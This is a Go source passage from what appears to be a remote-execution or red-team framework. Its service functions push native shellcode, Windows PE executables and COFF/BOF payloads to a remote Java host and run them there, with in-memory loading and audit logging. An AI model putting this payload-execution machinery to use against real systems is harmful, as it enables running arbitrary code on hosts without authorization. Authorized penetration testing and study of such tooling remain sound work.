			layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
		} else if probe["staging_dir"] != "" {
			layerArgs["staging_dir"] = []byte(probe["staging_dir"])
		}
		if strings.TrimSpace(in.PayloadPath) != "" {
			layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
		} else {
			layerArgs["payload"] = payload
		}
		if in.ArgText != "" {
			layerArgs["arg_text"] = []byte(in.ArgText)
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	}
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native payload execution RPC failed",
			Params:    map[string]any{"execution_mode": mode, "payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "native_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"execution_mode": mode, "declared_os": declOS, "declared_arch": declArch, "declared_bits": declBits, "payload_path": in.PayloadPath, "payload_len": len(payload)}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "shellcode",
		Source:        actorSource(actor, "execute_native_shellcode"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       layerID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: fmt.Sprintf("%s (%s/%s-%s)", mode, declOS, declArch, declBits),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed native shellcode (" + mode + ")", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "crashed": m["crashed"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) ExecuteNativePE(ctx context.Context, actor Actor, siteID string, in JavaNativePEInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_pe"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native PE execution rejected",
			Params:    map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	memMode, err := javaexec.NormalizeMemoryLoadMode(in.MemoryLoadMode)
	if err != nil {
		return nil, err
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	var peArch string
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
		peArch, err = javaexec.DetectPEMachine(payload)
		if err != nil {
			return nil, err
		}
	}
	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, in.PayloadPath), decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native PE target probe failed",
			Params:    map[string]any{"payload_path": in.PayloadPath, "staging_path": in.StagingPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	tgtOS, _, _ := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != "windows" {
		uerr := &javaexec.Error{Code: "unsupported_platform", Message: fmt.Sprintf("Windows PE execution requires a Windows target JVM (detected: %s)", tgtOS)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", uerr.Code, &store.ActivityDetails{
			Summary:   "Windows PE rejected on non-Windows target",
			Params:    map[string]any{"target_os": tgtOS, "payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(uerr),
			HighRisk:  true,
		})
		return nil, uerr
	}
	if peArch == "" && strings.TrimSpace(in.PayloadPath) != "" {
		inspArgs := map[string]any{
			"action":       []byte("inspect_pe_file"),
			"payload_path": []byte(strings.TrimSpace(in.PayloadPath)),
		}
		applyAllowedRootsArg(inspArgs, allowedRoots)
		inspResp, ierr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, inspArgs, 15000)
		if ierr != nil {
			s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", errorCodeOf(ierr), &store.ActivityDetails{
				Summary:   "Remote PE inspection RPC failed",
				Params:    map[string]any{"payload_path": in.PayloadPath},
				AuthScope: authScope,
				Result:    errorResultDetails(ierr),
				HighRisk:  true,
			})
			return nil, ierr
		}
		im := ntlvStringMap(inspResp.Data)
		if !inspResp.OK || im["ok"] == "0" {
			perr := &javaexec.Error{
				Code:    firstNonEmpty(inspResp.ErrorCode, im["error_code"], "invalid_payload"),
				Message: firstNonEmpty(inspResp.ErrorMessage, im["error_message"], "failed to inspect remote PE header"),
			}
			s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, decisionForJavaExecCode(perr.Code), perr.Code, &store.ActivityDetails{
				Summary:   "Remote PE inspection rejected",
				Params:    map[string]any{"payload_path": in.PayloadPath},
				AuthScope: authScope,
				Result:    errorResultDetails(perr),
				HighRisk:  true,
			})
			return nil, perr
		}
		peArch = strings.TrimSpace(im["pe_arch"])
	}
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], peArch)
	if herr != nil {
		nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", nerr.Code, &store.ActivityDetails{
			Summary:   "Windows native helper unavailable",
			Params:    map[string]any{"pe_arch": peArch},
			AuthScope: authScope,
			Result:    errorResultDetails(nerr),
			HighRisk:  true,
		})
		return nil, nerr
	}
	layerArgs := map[string]any{
		"action":           []byte("exec_pe"),
		"timeout_ms":       []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
		"memory_load_mode": []byte(memMode),
		"helper_bytes":     helperBin,
		"helper_sha256":    []byte(helperSHA),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if strings.TrimSpace(in.PayloadPath) != "" {
		layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
	} else {
		layerArgs["payload"] = payload
	}
	if strings.TrimSpace(in.ExportName) != "" {
		layerArgs["export_name"] = []byte(strings.TrimSpace(in.ExportName))
	}
	if in.ArgText != "" {
		layerArgs["arg_text"] = []byte(in.ArgText)
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native PE execution RPC failed",
			Params:    map[string]any{"payload_path": in.PayloadPath, "export_name": in.ExportName, "arg_text": in.ArgText},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	if in.ArgText != "" {
		if resp.Data == nil {
			resp.Data = make(map[string]any)
		}
		if _, exists := resp.Data["arg_text_supported"]; !exists {
			resp.Data["arg_text_supported"] = "0"
		}
		if _, exists := resp.Data["arg_text_note"]; !exists {
			resp.Data["arg_text_note"] = "Helper PE mode only carries export_name in the arg frame; PE command-line arg_text is accepted for compatibility and not forwarded to the PE entrypoint"
		}
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "pe_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"platform_id": platID, "payload_path": in.PayloadPath, "payload_len": len(payload), "export_name": in.ExportName}
	if in.ArgText != "" {
		reqSummary["arg_text"] = in.ArgText
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "pe",
		Source:        actorSource(actor, "execute_native_pe"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(in.ExportName, in.PayloadPath, platID),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed Windows PE via isolated helper", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) ExecuteNativeBOF(ctx context.Context, actor Actor, siteID string, in JavaNativeBOFInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_bof"
	if actor.Type == "mcp" {
		actName = "mcp.java_exec_native_bof"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.BOFPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native COFF/BOF execution rejected",
			Params:    map[string]any{"bof_path": in.BOFPath, "bof_entry": in.BOFEntry},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	normReq, err := javaexec.NormalizeBOFRequest(javaexec.JavaExecNativeBOFRequest{
		BOFBytesB64:    in.BOFBytesB64,
		BOFBytesHex:    in.BOFBytesHex,
		BOFPath:        in.BOFPath,
		BOFEntry:       in.BOFEntry,
		Args:           in.Args,
		BOFArgsB64:     in.BOFArgsB64,
		TimeoutMS:      in.TimeoutMS,
		MemoryLoadMode: in.MemoryLoadMode,
		StagingPath:    in.StagingPath,
	})
	if err != nil {
		return nil, err
	}
	var payload []byte
	var bofArch string
	if normReq.BOFPath == "" {
		payload, _, err = javaexec.DecodeClassBytes(normReq.BOFBytesB64, normReq.BOFBytesHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
		bofArch, err = javaexec.DetectCOFFMachine(payload)
		if err != nil {
			return nil, err
		}
	}
	packedArgs, err := javaexec.ResolveBOFArgs(normReq.Args, normReq.BOFArgsB64)
	if err != nil {
		return nil, err
	}

	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(normReq.TimeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, normReq.BOFPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native COFF/BOF execution denied",
			Params:    map[string]any{"bof_path": normReq.BOFPath, "bof_entry": normReq.BOFEntry},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, normReq.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(normReq.StagingPath, normReq.BOFPath), decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native COFF/BOF target probe failed",
			Params:    map[string]any{"bof_path": normReq.BOFPath, "staging_path": normReq.StagingPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	tgtOS, _, _ := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != "windows" {
		uerr := &javaexec.Error{Code: "unsupported_platform", Message: fmt.Sprintf("Windows COFF/BOF execution requires a Windows target JVM (detected: %s)", tgtOS)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, normReq.BOFPath, "allow", uerr.Code, &store.ActivityDetails{
			Summary:   "Windows COFF/BOF rejected on non-Windows target",
			Params:    map[string]any{"target_os": tgtOS, "bof_path": normReq.BOFPath},
			AuthScope: authScope,
			Result:    errorResultDetails(uerr),
			HighRisk:  true,
		})
		return nil, uerr
	}

	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], bofArch)
	if herr != nil {
		nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, normReq.BOFPath, "allow", nerr.Code, &store.ActivityDetails{
			Summary:   "Windows native helper unavailable",
			Params:    map[string]any{"bof_arch": bofArch},
			AuthScope: authScope,
			Result:    errorResultDetails(nerr),
			HighRisk:  true,
		})
		return nil, nerr
	}

	layerArgs := map[string]any{
		"action":           []byte("exec_bof"),
		"bof_entry":        []byte(normReq.BOFEntry),
		"timeout_ms":       []byte(strconv.FormatUint(uint64(normReq.TimeoutMS), 10)),
		"memory_load_mode": []byte(normReq.MemoryLoadMode),
		"helper_bytes":     helperBin,
		"helper_sha256":    []byte(helperSHA),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if normReq.StagingPath != "" {
		layerArgs["staging_dir"] = []byte(normReq.StagingPath)
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if normReq.BOFPath != "" {
		layerArgs["payload_path"] = []byte(normReq.BOFPath)
	} else {
		layerArgs["payload"] = payload
	}
	if len(packedArgs) > 0 {
		layerArgs["bof_args"] = packedArgs
	}

	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, normReq.TimeoutMS+6000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, normReq.BOFPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native COFF/BOF execution RPC failed",
			Params:    map[string]any{"bof_path": normReq.BOFPath, "bof_entry": normReq.BOFEntry},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "bof_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{
		"platform_id": platID,
		"bof_path":    normReq.BOFPath,
		"bof_entry":   normReq.BOFEntry,
		"payload_len": len(payload),
		"args_len":    len(packedArgs),
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "bof",
		Source:        actorSource(actor, "java_exec_native_bof"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(normReq.BOFEntry, normReq.BOFPath, platID),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed Windows COFF/BOF via isolated helper", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) maybePrestageFFMAdapter(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, probe map[string]string, memMode string) {
	if memMode == javaexec.MemoryLoadDisk {
		return
	}
	if probe["ffm_supported"] != "1" || probe["ffm_available"] != "1" {
		return
	}
	tgtOS, _, _ := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != "linux" {
		return
	}
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.pluginClients[site.ID]
	alreadyStaged := cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint && cur.stagedHostLayers[assets.PluginIDJavaCodeExecFfmAdapter] != ""
	s.mu.Unlock()
	if alreadyStaged {
		return
	}
	_, _ = s.invokeJavaExecHostLayer(ctx, site, keys, pc, assets.PluginIDJavaCodeExecFfmAdapter, "1.0.0", map[string]any{"action": []byte("probe")}, 8000)
}

func normalizeFFMCallArgs(callArgs map[string]any) {
	if callArgs == nil {
		return
	}
	if _, hasArgsJSON := callArgs["args_json"]; hasArgsJSON {
		return
	}
	rawList, ok := callArgs["native_args"].([]any)
	if !ok || len(rawList) == 0 {
		return
	}
	types := make([]string, 0, len(rawList))
	vals := make([]any, 0, len(rawList))
	for _, item := range rawList {
		if m, isMap := item.(map[string]any); isMap {
			t := strings.TrimSpace(fmt.Sprint(m["type"]))
			if t == "" || t == "<nil>" {
				t = "i64"
			}
			types = append(types, t)
			vals = append(vals, m["value"])
		} else {
			types = append(types, "i64")
			vals = append(vals, item)
		}
	}
	if rawJSON, err := json.Marshal(vals); err == nil {
		callArgs["args_json"] = string(rawJSON)
		if _, hasCSV := callArgs["arg_types_csv"]; !hasCSV {
			callArgs["arg_types_csv"] = strings.Join(types, ",")
		}
		delete(callArgs, "native_args")
	}
}

func actorSource(actor Actor, mcpName string) string {
	if actor.Type == "mcp" {
		return mcpName
	}
	return "java_exec"
}

func toNTLVMap(in map[string]any) map[string]any {
	out := make(map[string]any, len(in))
	for k, v := range in {
		switch val := v.(type) {
		case string:
			out[k] = []byte(val)
		case []byte:
			out[k] = val
		case bool:
			out[k] = val
		case int:
			out[k] = int32(val)
		case int64:
			out[k] = val
		case float64:
			out[k] = []byte(strconv.FormatFloat(val, 'g', -1, 64))
		case map[string]any:
			out[k] = toNTLVMap(val)
		case []any:
			arr := make([]any, len(val))
			for i, item := range val {
				if m, ok := item.(map[string]any); ok {
					arr[i] = toNTLVMap(m)
				} else {
					arr[i] = []byte(fmt.Sprint(item))
				}
			}
			out[k] = arr
		case nil:
		default:
			out[k] = []byte(fmt.Sprint(val))
		}
	}
	return out
}
